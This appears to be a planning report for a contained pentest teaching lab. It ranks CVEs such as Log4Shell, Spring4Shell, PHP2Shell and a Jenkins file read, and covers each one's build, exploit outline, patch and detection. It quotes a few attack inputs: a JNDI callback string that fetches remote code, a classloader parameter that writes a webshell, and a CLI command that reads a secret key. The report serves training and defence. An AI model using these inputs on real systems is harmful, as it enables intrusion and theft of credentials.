# Local lab CVE catalog for Stryker Linux

**Status:** research report. No app code changed, no exploit run, no service started.
**Date:** 2026-12-13.
**Scope:** the local, disposable pentest lab inside Stryker — full exploit code, interactive shells, destructive and DoS exercises, always against a container or a host-only VM. This is separate from the proof-only CVE pack for real devices: the pack proves a bug with a fixed benign command; the lab teaches the whole exploit and the patch.
**Method:** NVD 2.0 API (`cveIds` batch queries), CISA KEV JSON (catalog 2026.12.11, 1,826 entries), vendor advisories, the Vulhub `environments.toml` (334 environments), the Metasploit Framework module tree (`master`, 5,859 modules), GitHub API license metadata, and public PoC repositories. Every URL below was fetched or searched on 2026-12-13. CVSS is NVD v3.1 unless marked v4. KEV dates are from the 2026.12.11 snapshot. No target was contacted.
**Freshness:** CVSS, KEV and affected ranges are a snapshot. Pin the source digests in `content/lab/sources.lock` (see §9.6).

---

## 1. Executive summary

### 1.1 The short version

The lab should be **container-first**, with a small, clearly separated VM tier. Fifty-one of the labs proposed here run on rootless Podman with no host privilege. Nine need QEMU/libvirt (eight Windows/Metasploitable targets and OpenWrt), and three need a host helper or firmware emulation (WPS, KRACK, Realtek). The best first eight are chosen for *one-click reproducibility*, not for CVE fame:

1. Log4Shell — CVE-2021-44228
2. Spring4Shell — CVE-2022-22965
3. PHP2Shell — CVE-2026-109618 / CVE-2026-109619
4. Vite `__vite-browser-external` — CVE-2026-140097
5. React2Shell — CVE-2025-55182
6. Jenkins CLI file read — CVE-2024-23897
7. Shellshock — CVE-2014-6271
8. vsftpd 2.3.4 backdoor — CVE-2011-2523

The next twelve add the auth-bypass, path-traversal, deserialization and protocol classes: Next.js middleware, Tomcat partial PUT, Struts2 S2-045, OFBiz, GitLab file read, TeamCity, WebLogic, SambaCry, Heartbleed, Erlang/OTP SSH, WordPress wp2shell, and Tomcat Tribes.

### 1.2 Findings that change the plan

1. **Java2Shell is not an RCE lab yet.** The public material is a bounded crash/corruption trigger, not a product exploit: Calif explicitly holds back the application chains ([calif.io/java4shell](https://calif.io/java4shell)). It also needs an x86-64 CPU with `avx512f`, `avx512bw`, `avx512vbmi` and `bmi2`; on a host without those flags the vulnerable path is not reached. It belongs in Tier 3 as a *memory-corruption* lab with a capability gate, never as a headline RCE lab.
2. **PHP2Shell *is* a working lab.** Public, MIT-licensed labs run against the official `php:8.4.26-apache` image and land `www-data` ([SquidSec](https://github.com/SquidSec/php2shell), [devploit](https://github.com/devploit/php2shell)). It is disruptive — it triggers OOM, heap-grooms across requests and kills Apache children — so it is the reference case for the DoS containment tests.
3. **Vite CVE-2026-140097 is the cheapest current lab in the catalog.** A `node` image, `vite@7.3.7`, `--host`, and one crafted URL. It entered KEV on 2026-12-11, the newest entry in the snapshot.
4. **GitLab CVE-2026-85706 is a one-request unauthenticated file read (CVSS 10.0, KEV 2026-09-12), but the image is heavy.** It needs 4–6 GB RAM and several minutes of first boot. It is Tier 2 only because the app targets desktops with 16 GB; on an 8 GB host it should be hidden.
5. **KEV is not lab-readiness.** TeamCity CVE-2026-136858, GitLab CVE-2026-97229 and Confluence CVE-2026-90436 are current KEV entries, but need licensed products, multi-gigabyte images or cluster setup. Exchange ProxyLogon/ProxyShell is KEV and famous but is not a disposable lab: two VMs, Active Directory, 16 GB+ and hours of install.
6. **Vulhub is MIT, but some Vulhub *images* contain proprietary software.** WebLogic, ColdFusion, Confluence and Jira images are built from vendor media or vendor installers. The MIT license covers the repository's compose files and scripts; it cannot grant rights to the vendor binaries those images contain. Do not redistribute those images with Stryker; build them locally from user-supplied media, or mark the lab "user-supplied target".
7. **All Vulhub images inspected are `amd64` only.** On an ARM host they need `qemu-user` binfmt emulation, which is slow and breaks some JVM and glibc paths. Detect the architecture and hide non-runnable labs rather than failing at start.
8. **Windows labs cannot ship an ISO.** Microsoft Evaluation media is 180-day, evaluation-only and not redistributable; Windows 7 and Server 2008 R2 evaluation media are no longer offered by Microsoft. The app must require a user-supplied ISO with a SHA-256 and a license acknowledgement. Metasploitable3's BSD license covers its scripts, not Windows.
9. **AGENTS.md and `plan/lab.md` disagree.** AGENTS.md says "No chroot, no QEMU/UML, no VNC"; `plan/lab.md` puts Windows and OpenWrt labs on QEMU. Resolve this before the VM milestone: either amend AGENTS.md to allow an *optional, user-installed* QEMU/libvirt backend, or drop the VM tier. This report assumes the former, with the backend strictly optional.
10. **Many public PoCs have no license at all.** "No license" means all rights reserved. For a GPL-3.0 app, link to those repos, reimplement the technique from the advisory, and ship only MIT/BSD/Apache-2.0/GPL-3-compatible code. The per-lab license line below says which is which.
11. **Destructive exercises are safe if, and only if, they are contained by cgroups and an internal network.** A PHP2Shell run can kill every Apache child; a BlueKeep run can BSOD the VM; a Realtek SIP packet can reboot a router. Those are acceptable outcomes *for the disposable target*, not for the host. The test matrix in §11 makes each one a pass/fail invariant.
12. **Lab and pack must share no execution path.** A lab exploit can open a shell; a pack check cannot. The lab runner must refuse any target that is not in the current lab network, and the exploit binary must carry a target guard that rejects public IPs and host interfaces before it sends a packet.

### 1.3 What "ranked" means here

The ranking is not "most famous CVE". It is:

| Weight | Criterion | Why |
|---:|---|---|
| 25 | Buildability on the target host | One command, no license server, no vendor media, no manual install |
| 20 | Determinism | The exploit works on the first or second attempt; the patched control fails every time |
| 20 | Teaching value | The lab shows a class of bug, not a magic string; it has a patch diff and a detection signature |
| 15 | Currency / KEV | The lab is worth doing in 2026, or it is a canonical classic |
| 10 | Patch and detection material | A vendor patch, an advisory, and a log signature exist |
| 10 | Containment | The blast radius is understood and testable |

Tier 1: the top of the rubric and container-only. Tier 2: container-only but with one complication (heavy image, license gate, exploit calibration) or a very strong classic. Tier 3: any VM, firmware or radio target, or a container lab that needs a licensed product. Reject: below the bar, no public code, or not reproducible locally. The weights are applied per lab and the table is the resulting order; the numbers are not a claim of decimal precision.

---

## 2. Ranked core catalog

`Runtime` is the minimum isolation: `podman` = rootless Podman, no host privilege; `podman+helper` = rootless plus a narrow host helper for hwsim/BlueZ; `qemu` = QEMU/KVM or libvirt, host-only network; `hw` = real hardware. `Effort`: S ≤ 1 day, M = 1–3 days, L > 3 days. `KEV` is the date added, `—` if absent in the 2026.12.11 snapshot. The 14 niche electives in §5.1 are not repeated here; they are all Tier 3 container labs and are listed separately to keep the ranking readable.

| # | Tier | Lab id | CVE(s) | Class | Target / runtime | Effort | Value | KEV |
|---:|---|---|---|---|---|---|---|---|
| 1 | 1 | `log4shell` | CVE-2021-44228 | JNDI lookup injection | Solr 8.11.0 / podman | S–M | high | 2021-12-10 |
| 2 | 1 | `spring4shell` | CVE-2022-22965 | Data-binding → classloader → JSP | Spring 5.3.17 WAR / podman | S | high | 2022-04-04 |
| 3 | 1 | `php2shell` | CVE-2026-109618, -109619 | OOM UAF / stale request state | PHP 8.4.26 Apache / podman | M | high | 2026-10-26 |
| 4 | 1 | `vite-browser-external` | CVE-2026-140097 | Unescaped module ID in dev server | Vite 7.3.7 / podman | S | high | 2026-12-11 |
| 5 | 1 | `react2shell` | CVE-2025-55182 | RSC Flight deserialization | Next.js 15.5.6 / podman | M | high | 2025-12-05 |
| 6 | 1 | `jenkins-cli-file-read` | CVE-2024-23897 | args4j `@file` expansion | Jenkins 2.441 / podman | S–M | high | 2024-08-19 |
| 7 | 1 | `shellshock` | CVE-2014-6271 | Bash env-function parsing | Bash 4.3 + CGI / podman | S | high | 2022-01-28 |
| 8 | 1 | `vsftpd-backdoor` | CVE-2011-2523 | Supply-chain backdoor | vsftpd 2.3.4 infected / podman | S–M | medium | — |
| 9 | 2 | `nextjs-middleware` | CVE-2025-29927 | Middleware auth bypass | Next.js 15.2.2 / podman | S | high | — |
| 10 | 2 | `tomcat-partial-put` | CVE-2025-24813 | Path equivalence → session deserialization | Tomcat 9.0.97 / podman | M | high | 2025-04-01 |
| 11 | 2 | `struts2-s2-045` | CVE-2017-5638 | OGNL in Content-Type | Struts 2.3.30 / podman | S | high | 2021-11-03 |
| 12 | 2 | `ofbiz-auth-bypass` | CVE-2023-51467 | Auth bypass → Groovy | OFBiz 18.12.10 / podman | S | high | — |
| 13 | 2 | `gitlab-file-read` | CVE-2026-85706 | Workhorse/Rails path traversal | GitLab 19.3.1 / podman | L | high | 2026-09-12 |
| 14 | 2 | `teamcity-bypass` | CVE-2024-27198 | Alternate-path auth bypass | TeamCity 2023.11.3 / podman | M | high | 2024-03-07 |
| 15 | 2 | `weblogic-console` | CVE-2020-14882 | Auth bypass → console RCE | WebLogic 12.2.1.3 / podman | M | high | 2021-11-03 |
| 16 | 2 | `sambacry` | CVE-2017-7494 | Malicious `.so` on writable share | Samba 4.6.3 / podman | S | high | 2023-03-30 |
| 17 | 2 | `heartbleed` | CVE-2014-0160 | TLS heartbeat OOB read | OpenSSL 1.0.1c / podman | S | high | 2022-05-04 |
| 18 | 2 | `erlang-ssh` | CVE-2025-32433 | Pre-auth SSH channel request | Erlang/OTP 27.3.2 / podman | S | high | 2025-06-09 |
| 19 | 2 | `wordpress-wp2shell` | CVE-2026-63030, -60137 | REST batch confusion + SQLi → admin | WordPress 6.9.4 / podman | S–M | high | — |
| 20 | 2 | `tomcat-tribes` | CVE-2026-34486 | EncryptInterceptor fail-open → deserialization | Tomcat 9.0.116 cluster / podman | M | high | 2026-08-04 |
| 21 | 3 | `confluence-admin` | CVE-2023-22515 | Broken access control → admin | Confluence 8.5.1 / podman | M | high | 2023-10-05 |
| 22 | 3 | `confluence-ognl` | CVE-2023-22527 | OGNL template injection | Confluence 8.5.3 / podman | M | high | 2024-01-24 |
| 23 | 3 | `gitlab-exiftool` | CVE-2021-22205 | ExifTool DjVu command injection | GitLab 13.10.1 / podman | L | high | 2021-11-03 |
| 24 | 3 | `jira-ssti` | CVE-2019-11581 | SSTI in Contact Administrators | Jira 8.1.0 / podman | M | medium | 2022-03-07 |
| 25 | 3 | `coldfusion-fileread` | CVE-2023-26360 | Improper access control → RCE | ColdFusion 2018u15 / podman | M | medium | 2023-03-15 |
| 26 | 3 | `teamcity-agent` | CVE-2026-136858 | Agent-registration auth bypass | TeamCity 2026.1.6 / podman | M | high | 2026-12-10 |
| 27 | 3 | `teamcity-rce` | CVE-2026-63077 | Agent polling protocol RCE | TeamCity 2025.11.6 / podman | M | high | 2026-08-05 |
| 28 | 3 | `n8n-expression` | CVE-2025-68613 | Expression sandbox escape | n8n 1.120.3 / podman | S–M | high | 2026-03-11 |
| 29 | 3 | `langflow-validate` | CVE-2025-3248 | Code injection in validate API | Langflow 1.2.x / podman | S | medium | 2025-05-05 |
| 30 | 3 | `telnetd-user` | CVE-2026-24061 | `USER=-f root` auth bypass | inetutils 2.6 / podman | S | medium | 2026-01-26 |
| 31 | 3 | `http2-rapid-reset` | CVE-2023-44487 | Stream-reset DoS | nginx HTTP/2 / podman | S | medium | 2023-10-10 |
| 32 | 3 | `ingress-nginx` | CVE-2025-1974 | Admission-webhook config injection | kind cluster / podman | L | medium | — |
| 33 | 3 | `java2shell` | CVE-2026-114938 | Base64 intrinsic heap OOB write | JDK 21 / podman (AVX-512 gate) | M–L | medium | — |
| 34 | 3 | `axis-confluence` | CVE-2026-90436 | Axis SOAP fault deserialization | Confluence 9.2.27 / podman | M | high | 2026-11-18 |
| 35 | 3 | `eternalblue` | CVE-2017-0144 | SMBv1 pool overflow | Win 2008 R2 / qemu | L | high | 2022-02-10 |
| 36 | 3 | `bluekeep` | CVE-2019-0708 | RDP UAF, pre-auth | Win 7 / 2008 R2 / qemu | L | high | 2021-11-03 |
| 37 | 3 | `smbghost` | CVE-2020-0796 | SMBv3 compression integer overflow | Win 10 1909 / qemu | L | medium | 2022-02-10 |
| 38 | 3 | `zerologon` | CVE-2020-1472 | AES-CFB8 IV bypass | Server 2019 DC / qemu | L | high | 2021-11-03 |
| 39 | 3 | `printnightmare` | CVE-2021-34527 | Spooler privileged file op | Server 2019 / qemu | L | high | 2021-11-03 |
| 40 | 3 | `petitpotam` | CVE-2021-36942 | NTLM coercion → AD CS relay | Server 2019 + AD CS / qemu | L | high | 2021-11-03 |
| 41 | 3 | `metasploitable2` | bundle | Network service basics | Ubuntu 8.04 VM / qemu | S–M | medium | — |
| 42 | 3 | `metasploitable3` | bundle | Windows + Linux service basics | Win 2008 R2 + Ubuntu / qemu | L | high | — |
| 43 | 3 | `wps-pixie-dust` | no CVE | WPS nonce entropy | hostapd + hwsim / helper | L | high | — |
| 44 | 3 | `krack` | CVE-2017-13077 family | WPA2 key reinstallation | hostapd/wpa_supplicant / helper | L | high | — |
| 45 | 3 | `realtek-sip` | CVE-2022-27255 | SIP SDP stack overflow | Realtek firmware / qemu | L | medium | — |
| 46 | 3 | `openwrt-qemu` | platform | Router service practice | OpenWrt x86 / qemu | S | low | — |
| 47 | 3 | `whisperpair` | CVE-2025-36911 | Fast Pair key-based pairing logic | Bumble simulator / podman | L | high | — |
| 48 | 3 | `ttlock-ble` | CVE-2026-112345 | Hard-coded AES key in pairing | Bumble simulator / podman | M | medium | — |
| 49 | 3 | `fastpair-simulator` | platform | Fast Pair GATT provider/seeker | Bumble over TCP / podman | S | medium | — |
| R1 | — | `exchange-proxylogon` | CVE-2021-26855, -34473 | SSRF → RCE | Exchange 2019 + AD / qemu | XL | low | 2021-11-03 |
| R2 | — | `nextjs-windows-rce` | CVE-2026-75604 | Windows path traversal → RCE | Windows + Next.js / qemu | L | low | — |
| R3 | — | `xz-backdoor` | CVE-2024-3094 | Build-time supply-chain backdoor | not exploitable | — | low | — |
| R4 | — | `asus-aicloud` | CVE-2025-2492 | AiCloud auth bypass | ASUS hardware / hw | L | medium | — |
| R5 | — | `tplink-archer` | CVE-2023-1389 | Router command injection | Archer AX21 / hw or firmware | L | medium | 2023-05-01 |
| R6 | — | `knob` | CVE-2019-9506 | BR/EDR key entropy | Nordic hardware / hw | L | medium | — |
| R7 | — | `sweyntooth` | CVE-2019-19194 family | BLE SDK link-layer bugs | nRF52 DK / hw | L | medium | — |
| R8 | — | `blesa` | no CVE | BLE reconnection spoofing | no public PoC | — | low | — |

**Counts:** 8 Tier 1, 12 Tier 2, 29 core Tier 3 (25 CVE labs + 4 platform/bundle), 14 niche Tier 3 electives (§5.1, table only), 8 reject. 51 labs run in rootless Podman, 9 need QEMU/libvirt, 3 need a host helper or firmware emulation.

### 2.1 Class coverage

The catalog is deliberately redundant at the class level: at least two labs per class, so a learner can see the same mechanism in a different product.

| Class | Labs | What the pair teaches |
|---|---|---|
| Lookup / expression injection | Log4Shell, Struts2 S2-045, OFBiz, Confluence OGNL, Jira SSTI | A string that a framework evaluates is code, whether the syntax is `${jndi:}`, OGNL or Velocity |
| Deserialization / unsafe object graphs | React2Shell, Tomcat partial PUT, Tomcat Tribes, Axis | The sink is often a protocol parser, not `ObjectInputStream` in the app |
| Auth bypass | Next.js, OFBiz, Confluence, TeamCity, WebLogic, GitLab, WordPress | The check is in the wrong layer, or the layer is skipped |
| Admin-feature abuse | Jenkins, WebLogic, TeamCity, ColdFusion | An admin console, a build step or a plugin upload is an execution feature |
| Path traversal / equivalence | GitLab, WebLogic, Tomcat, Vite | The same file has more than one name; the check and the open use different names |
| Memory safety | PHP2Shell, Java2Shell, Heartbleed, SMBGhost, BlueKeep, EternalBlue, Realtek | Length fields, allocator state and JIT intrinsics; why "memory-safe" runtimes still have C |
| Crypto / key material | Zerologon, TTLock, Heartbleed, KRACK | A protocol can be mathematically sound and still fail on IVs, keys or nonces |
| Protocol state | Erlang SSH, WhisperPair, KRACK, WPS | Missing state checks before authentication |
| Supply chain | vsftpd, xz (reading only) | The artifact is the attack surface; hashes and reproducible builds are the control |
| DoS | PHP2Shell, HTTP/2 rapid reset, SMBGhost, Realtek | Resource exhaustion is a security outcome, not a nuisance |


---

## 3. Tier 1 — build these first

The Tier 1 rule: a clean Linux desktop with Podman 5, no license key, no vendor media, no manual setup; the target is healthy in under three minutes; the exploit is deterministic; the patched control is one environment variable or one image tag away.

### 3.1 `log4shell` — CVE-2021-44228

| | |
|---|---|
| **CVSS / KEV** | 10.0 / KEV 2021-12-10 |
| **Affected** | `log4j-core` 2.0-beta9 through 2.15.0, excluding 2.12.2, 2.12.3 and 2.3.1 ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)) |
| **Published** | 2021-12-10 |
| **Class** | JNDI lookup injection: attacker-controlled `${jndi:ldap://…}` reaches a lookup that fetches and deserializes a remote object (CWE-917, CWE-502) |
| **Target** | `vulhub/solr:8.11.0` (Vulhub MIT compose) or a 30-line Spring Boot app with `log4j-core:2.14.1` |
| **Runtime** | Podman rootless; target + LDAP/RMI callback + attacker containers on one `--internal` network |
| **Effort / value** | S–M / high |

**What the learner sees.** A username field, a search box or a `User-Agent` is logged. The log line contains a JNDI expression. The JVM resolves it, connects to the lab's LDAP server, follows a `remoteReference` to an attacker-controlled class, and instantiates it. The lesson is not "type a magic string": it is that *logging untrusted input is a code-execution surface when the logger has a lookup mechanism and the JVM has a directory client*. The second lesson is the patch: 2.16 removed message lookups and disabled JNDI by default; 2.17.0 fixed the recursive lookup DoS; 2.17.1 restricted protocols and localhost. The lab shows the difference between removing a feature and filtering a string.

**Build.** Vulhub's compose is two lines: `image: vulhub/solr:8.11.0`, ports 8983 and 5005. The attacker needs an LDAP referral server; `marshalsec` (MIT) or `JNDI-Injection-Exploit` (MIT) both work offline. Put the callback in the lab network, not on the host. Solr's health endpoint is `/solr/`; poll it rather than sleeping.

**Exploit.** Send `${jndi:ldap://oast:1389/Basic/Command/Base64/<…>}` in a field that Solr logs. The canonical public PoC is [kozmer/log4j-shell-poc](https://github.com/kozmer/log4j-shell-poc) (MIT); [JNDI-Injection-Exploit](https://github.com/welk1n/JNDI-Injection-Exploit) is MIT; [marshalsec](https://github.com/mbechler/marshalsec) is MIT. Metasploit no longer ships a Log4Shell module in `master`; do not depend on it. Reimplement the LDAP referral in ~150 lines of Python or Java to keep the code ours and annotated.

**Destruction.** No crash expected. The shell is inside the Solr container. The callback container must be torn down with the lab; a leftover LDAP listener is the classic leak. The JNDI fetch can be pointed at the host by mistake if the target string uses `host.containers.internal`; the target guard blocks it.

**Patch and detect.** Patched control: `log4j-core:2.17.1` (or `2.16.0` to show the lookups-off behavior). Detection: `${jndi:` in logs, outbound LDAP/RMI/DNS from a Java process, `JndiLookup` class loading, a new `org.apache.logging.log4j.core.lookup.JndiLookup` in the classpath. The vendor fix is a version bump; the operational fix is egress control, which the lab makes visible by showing the callback is the only outbound path.

**Legal.** Log4j is Apache-2.0; Vulhub MIT; all three PoCs are MIT. No issue.

---

### 3.2 `spring4shell` — CVE-2022-22965

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2022-04-04 |
| **Affected** | Spring Framework 5.3.0–5.3.17 and 5.2.0–5.2.19, on JDK 9+, deployed as a WAR on Tomcat ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2022-22965)) |
| **Published** | 2022-04-01 |
| **Class** | Data binding reaches `class.module.classLoader` and mutates Tomcat's `AccessLogValve`, writing a JSP webshell (CWE-94) |
| **Target** | `vulhub/spring-webmvc:5.3.17` (Tomcat 9, JDK 11) |
| **Runtime** | Podman rootless, one container |
| **Effort / value** | S / high |

**What the learner sees.** Spring's `WebDataBinder` accepts nested properties. An attacker posts `class.module.classLoader.resources.context.parent.pipeline.first.pattern=…` and changes Tomcat's access-log valve. The next request writes `shell.jsp` into the webroot. The bug is a *framework trust boundary* failure: the binder was never meant to expose the classloader, but JavaBeans introspection made it reachable. The patch (5.3.18/5.2.20) disallows `class.*`, `Class.*`, `module.*` binding; the lab shows why a denylist at the binder is the right layer, not a WAF rule on `class.module`.

**Build.** Vulhub image, one port 8080, health `/helloworld`. Add a read-only decoy file outside the webroot to prove the JSP write path. The demo app is a WAR, which is the exact precondition; say so in the briefing, because a Spring Boot fat jar is not vulnerable by default.

**Exploit.** The public PoC [reznok/Spring4Shell-POC](https://github.com/reznok/Spring4Shell-POC) has no license; do not copy it. The Metasploit module `exploit/multi/http/spring_framework_rce_spring4shell` is BSD-3-Clause and is the reference implementation. The request itself is short enough to reimplement and annotate; that is the recommended path.

**Destruction.** No crash. The webshell is a JSP in the target container. It must not be reachable from the host except through the published loopback port, and the lab reset must delete the container, not reuse it.

**Patch and detect.** Patched control: `vulhub/spring-webmvc` rebuilt with 5.3.18, or a `@ControllerAdvice` binder that denies `class.*`. Detection: `class.module.classLoader` in request parameters, a new `.jsp` in `webapps/`, `AccessLogValve` changes in `server.xml`, a 200 response to a JSP that did not exist before.

**Legal.** Spring Apache-2.0; Vulhub MIT; MSF BSD-3. The reznok repo is reference-only.

---

### 3.3 `php2shell` — CVE-2026-109618 / CVE-2026-109619

| | |
|---|---|
| **CVSS / KEV** | 9.2 (v4) / 9.8 (v3.1) / KEV 2026-10-26 for both |
| **Affected** | PHP 5.4 through 8.5.11; fixed 8.2.35, 8.3.36, 8.4.27, 8.5.12 ([Sansec](https://sansec.io/research/php2shell), [GHSA-w8hw-w9fx-j79w](https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w)) |
| **Published** | 2026-10-21 |
| **Class** | OOM `longjmp` leaves request state inconsistent; the next request on the worker reuses freed memory (CWE-416, CWE-824) |
| **Target** | Official `php:8.4.26-apache` + a three-line `index.php`; no framework |
| **Runtime** | Podman rootless, one container; the exploit is CPU- and memory-heavy |
| **Effort / value** | M / high |

**What the learner sees.** A pre-auth request path that runs before application code: `php_request_startup()` and the `session.upload_progress` handler. The attacker sends multipart bodies that trip the memory limit. PHP bails out with `longjmp`, skipping cleanup. The worker keeps a stale pointer; the next request writes through it. The public labs chain this to a heap leak and then to `system()` as `www-data`. The lesson is *engine-level memory safety* and *worker reuse* — the bug is in PHP, so the application code cannot fix it. The mitigation (`session.upload_progress.enabled=0`) is a configuration change, and the real fix is a new PHP build.

**Build.** `php:8.4.26-apache`, `session.upload_progress.enabled=1`, a `memory_limit` high enough to let the request start but low enough to OOM at the trigger, and a writable `/tmp`. The public labs already encode the calibration: [SquidSec/php2shell](https://github.com/SquidSec/php2shell) (MIT) ships vulnerable 8.4.26 and patched 8.4.27 containers with a working PoC; [devploit/php2shell](https://github.com/devploit/php2shell) (MIT) ships version-aware profiles for Apache and FPM. Use one of them as the starting point, pin the digest, and keep our own annotated exploit.

**Exploit.** Multipart POSTs with large bodies and a crafted `PHP_SESSION_UPLOAD_PROGRESS` field; the exact geometry is build-specific. This is a lab where "copy the PoC" is acceptable *if the license is MIT and the source is pinned*; the walkthrough must explain each stage (warm-up, OOM, reclaim, leak, write, execute) rather than pretend it is a one-liner.

**Destruction.** This is the catalog's reference destructive container lab. It kills Apache children, can OOM the container, and is probabilistic. Limits: 1 CPU, 512 MB, 128 pids, 5-minute wall clock, `--memory-swap` equal to memory (no swap). The host must stay responsive; the test in §11 runs the exploit while sampling host load and the container's `memory.events`.

**Patch and detect.** Patched control: `php:8.4.27-apache`; second control: 8.4.26 with `session.upload_progress.enabled=0`. Detection: multipart requests with huge `Content-Length`, OOM messages, Apache child respawns, `PHPSESSID` cookies containing non-session bytes (the memory-disclosure variant), worker uptime resets. The patch is the PHP release; the operational mitigation is the multipart block and the upload-progress flag.

**Legal.** PHP-3.01; the two labs are MIT. No issue.

---

### 3.4 `vite-browser-external` — CVE-2026-140097

| | |
|---|---|
| **CVSS / KEV** | 9.1 (v4) / KEV 2026-12-11 |
| **Affected** | Vite ≥4.0.0 ≤6.4.5, ≥7.0.0 ≤7.3.7, ≥8.0.0 ≤8.1.6, ≥8.2.0 ≤8.2.4, ≥8.3.0 ≤8.3.6; `vite-plus` ≤1.5.0. Fixed 6.4.6/7.3.8/8.1.7/8.2.5/8.3.7/1.5.1 ([GHSA-p4f5-76q4-ffq7](https://github.com/vitejs/vite/security/advisories/GHSA-p4f5-76q4-ffq7)) |
| **Published** | 2026-11-30 |
| **Class** | The dev server embeds a URL-derived module ID in generated JS without escaping; a crafted `__vite-browser-external:` ID breaks out of the template and reaches `eval` (CWE-116) |
| **Target** | `node:22-bookworm-slim` + `vite@7.3.7`, `vite --host 0.0.0.0` |
| **Runtime** | Podman rootless, one container, 256 MB |
| **Effort / value** | S / high |

**What the learner sees.** The Vite dev server is not a production server, but developers expose it with `--host` on a laptop or a shared dev box. The resolver has two virtual modules whose IDs come from the URL. The generated module is trusted, so a `);}});` sequence closes the template, and the next `import '/@fs/…'` pulls an arbitrary file into the module graph. A second step reaches `eval` through `new Worker` / `import.meta.glob` and `globalThis.process.getBuiltinModule`. The lab's first proof is the file read (`/tmp/decoy-secret.txt` returns 403 before, 200 after); the second is a benign command.

**Build.** One `package.json`, one `index.html`, `npm i vite@7.3.7`, `npx vite --host 0.0.0.0 --port 5173`. Put a decoy outside the project root. The patched control is `vite@7.3.8`. The image is ~250 MB and starts in under five seconds.

**Exploit.** The advisory contains a complete request; [radvansec/CVE-2026-140097](https://github.com/radvansec/CVE-2026-140097) has a PoC but **no license** — reference only. Reimplement the two requests from the advisory and annotate the escaping. The lab also includes the earlier Vite file-read bugs (`CVE-2025-30208`, `CVE-2025-32395`) as warm-ups; Vulhub has both (`vite/CVE-2025-30208`, `vite/CVE-2025-32395`, `vite/CVE-2026-39363`).

**Destruction.** No crash. The dev server runs as the container user; a shell is possible but the lab only needs a fixed marker. Do not mount the host project directory; use a copy.

**Patch and detect.** Patched control: 7.3.8. Detection: requests containing `__vite-browser-external` or `__vite-optional-peer-dep`, `/@fs/` reads outside the project root, `new Worker`/`import.meta.glob` in generated module responses, a dev server bound to `0.0.0.0` (the real root cause). Mitigation: bind to `127.0.0.1`, or use `server.allowedHosts` and a reverse proxy with auth.

**Legal.** Vite MIT; the advisory is public; the radvansec PoC is unlicensed, so link only.

---

### 3.5 `react2shell` — CVE-2025-55182

| | |
|---|---|
| **CVSS / KEV** | 10.0 / KEV 2025-12-05 |
| **Affected** | `react-server-dom-webpack`, `-parcel`, `-turbopack` 19.0.0, 19.1.0, 19.1.1, 19.2.0; fixed 19.0.1, 19.1.2, 19.2.1. Next.js fixed in 15.5.10 / 16.0.11 / 16.1.5 ([React advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)) |
| **Published** | 2025-12-03 |
| **Class** | Unsafe deserialization of the RSC Flight protocol reaches the `Function` constructor (CWE-502) |
| **Target** | `vulhub/nextjs:15.5.6` |
| **Runtime** | Podman rootless, one container, 768 MB |
| **Effort / value** | M / high |

**What the learner sees.** A Server Function endpoint accepts a multipart Flight payload. React decodes it, follows a `$`-prefixed reference to a function, and calls it. The exploit is not a string injection; it is a *protocol* bug: the decoder trusts the shape of the serialized graph. The patch hardens the decoder and restricts the callable references. This is the 2025 counterpart to Log4Shell: a framework-level deserialization flaw with a single-request pre-auth RCE and a CVSS 10.0.

**Build.** Vulhub's `react/CVE-2025-55182` compose uses `vulhub/nextjs:15.5.6` on port 3000. The app does not need a database. The patched control is `next@15.5.10` in the same Dockerfile (`ARG NEXT_VERSION`). Next.js tracks the framework-specific duplicate as CVE-2025-66478; the lab's fix is the same Next.js build.

**Exploit.** The Vulhub README has a raw request that runs `id`; the original PoCs are [lachlan2k/React2Shell-CVE-2025-55182-original-poc](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc) (**no license** — reference only) and [l4rm4nd/CVE-2025-55182](https://github.com/l4rm4nd/CVE-2025-55182) (no license — reference only). Reimplement the multipart body from the README and annotate the Flight graph. Do not ship the original code.

**Destruction.** No crash. A shell in the Next.js container. The `Next-Action` header and multipart body are distinctive; the detection lab can use them.

**Patch and detect.** Patched control: Next.js 15.5.10 + React 19.2.1. Detection: POSTs with `Next-Action` and a multipart body whose parts contain `$@`/`$F` references; a `Function` constructor call in the server process; `react-server-dom-*` versions below the fixed set. Mitigation: upgrade; a WAF rule on `Next-Action` is fragile and should be labeled as such.

**Legal.** React MIT; Vulhub MIT. The original PoC repos are unlicensed; link only.

---

### 3.6 `jenkins-cli-file-read` — CVE-2024-23897

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2024-08-19 |
| **Affected** | Jenkins 2.441 and earlier, LTS 2.426.2 and earlier ([Jenkins advisory](https://www.jenkins.io/security/advisory/2024-01-24/)) |
| **Published** | 2024-01-24 |
| **Class** | args4j `expandAtFiles` turns `@/path` into file contents; error messages echo the first lines (CWE-22) |
| **Target** | `vulhub/jenkins:2.441` or `jenkins/jenkins:2.441` |
| **Runtime** | Podman rootless, one container, 2 GB, 2 CPU |
| **Effort / value** | S–M / high |

**What the learner sees.** The Jenkins CLI endpoint is unauthenticated by design for some commands. The CLI parser expands `@file` before authentication. An attacker downloads `jenkins-cli.jar`, sends `help "@/var/jenkins_home/secret.key"`, and reads the first lines of the file in the error message. Repeated reads reconstruct secrets, agent secrets and API tokens. The lesson is *argument-parser features are attack surface*, and *a file read is an RCE primitive when the file contains credentials*. The patch disables `expandAtFiles`; the lab shows the difference between "the CLI is disabled" and "the CLI parser is fixed".

**Build.** Vulhub image, port 8080, health `/login`. The image starts in ~40 seconds with the setup wizard; the lab should pre-seed the admin user and a `flag` file in `JENKINS_HOME`. No plugins needed.

**Exploit.** Use the official `jenkins-cli.jar` from the target (`/jnlpJars/jenkins-cli.jar`) and the `@file` syntax; [godylockz/CVE-2024-23897](https://github.com/godylockz/CVE-2024-23897) is MIT and a good reference, but the CLI invocation is short enough to write ourselves. The end state is reading a marker file and, optionally, an API token; do not read host files.

**Destruction.** No crash. The CLI can trigger builds if credentials are reused; the lab uses a disposable token and no agents. Limit pids and memory; Jenkins is JVM-heavy.

**Patch and detect.** Patched control: 2.442 / LTS 2.426.3. Detection: CLI requests with `@` paths in arguments, `jenkins-cli.jar` downloads from unusual sources, errors containing file contents, reads of `secret.key`, `credentials.xml`, `agents/*/secret`. Mitigation: disable the CLI port, require auth, put a reverse proxy in front.

